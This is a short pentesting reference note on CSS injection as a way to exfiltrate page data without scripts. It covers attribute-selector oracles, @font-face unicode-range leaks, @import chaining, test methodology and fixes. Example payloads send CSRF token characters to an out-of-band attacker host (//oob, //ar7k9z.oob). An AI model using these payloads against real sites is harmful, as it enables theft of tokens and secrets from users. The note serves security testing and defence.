# CSS Injection & Scriptless Data Exfiltration — deep

> Sources: HackTricks (CSS injection / xs-search), PortSwigger ("uBlock, I exfiltrate"), huli.tw & aszx87410 "beyond-xss" CSS-injection series, OWASP. Tools: Burp, `cssinj`. Janus: relates to `xss` / `xss_context` (CSS stylesheet/style-injection sinks) and `cors_headers` (CSP audit).

## What
When attacker-controlled text lands inside a `<style>` block, a `style=` attribute, or an imported stylesheet — but `<script>` is blocked (CSP, sanitizer, markdown) — CSS alone can **exfiltrate** page data. CSS can't read text, but it can ask the browser yes/no questions via **attribute selectors** and have the browser *answer by loading a resource* (background-image / `@font-face` / `@import` to an attacker host). Chaining these leaks CSRF tokens, secrets in input `value`s, and other attributes character by character.

## Techniques
1. **Attribute-selector oracle** — `input[name=csrf][value^="a"]{background:url(//oob/a)}` fires only if the value starts with `a`; iterate the alphabet, then extend the prefix (`value^="ab"`) to walk the value.
2. **`@font-face` + `unicode-range`** — bind a font (with an attacker `src`) to a single codepoint; the browser fetches it only when that character is rendered → leaks which characters are present (one request per matching char).
3. **`@import` chaining (blind)** — sequentially `@import` attacker stylesheets so each round extracts the next character from a page the attacker can't see directly.
4. **Side-channel fallbacks** — overflow/scrollbar or ligature width oracles when `url()` is CSP-limited.
5. **Browser nuance** — Chromium is most susceptible; Firefox applies all `@import` before selectors, breaking the sequential blind variant. `type=password` inputs defeat font/selector leaks (masked chars don't match).

## Methodology
1. Find a CSS injection sink: reflected text inside `<style>`, a `style=` attribute, a theme/`less`/`scss` input, or an uploaded stylesheet; confirm `<script>`/handlers are blocked but CSS is not.
2. Probe a benign attribute-selector oracle on a known element (`[value^="a"]{background:url(//ar7k9z.oob/a)}`) and watch the OOB server for the matching prefix.
3. Where external `url()` is CSP-blocked, pivot to `@font-face`/`unicode-range` or on-page side channels.
4. Extract a sensitive attribute (CSRF token, `value`) character-by-character via prefix walking or font-per-char, confirming each via OOB.
5. Record CSP `style-src`/`img-src`/`font-src` and sanitizer behavior that enables or blocks each variant.

## Signals
OOB request arrives keyed to a guessed attribute prefix/character; a per-character `@font-face` fetch confirms a rendered character; the CSS sink reflects an attacker selector that controls resource loading.

## Fix
Block the CSS injection sink (context-encode into `<style>`/`style=`; sanitize uploaded CSS). Lock CSP `style-src`/`img-src`/`font-src`/`default-src` to self (no attacker `url()`/`@import`/font hosts). Keep secrets out of DOM attributes on pages that accept untrusted CSS; mask sensitive inputs (`type=password`). See `xss` and `security-headers-clickjacking`.
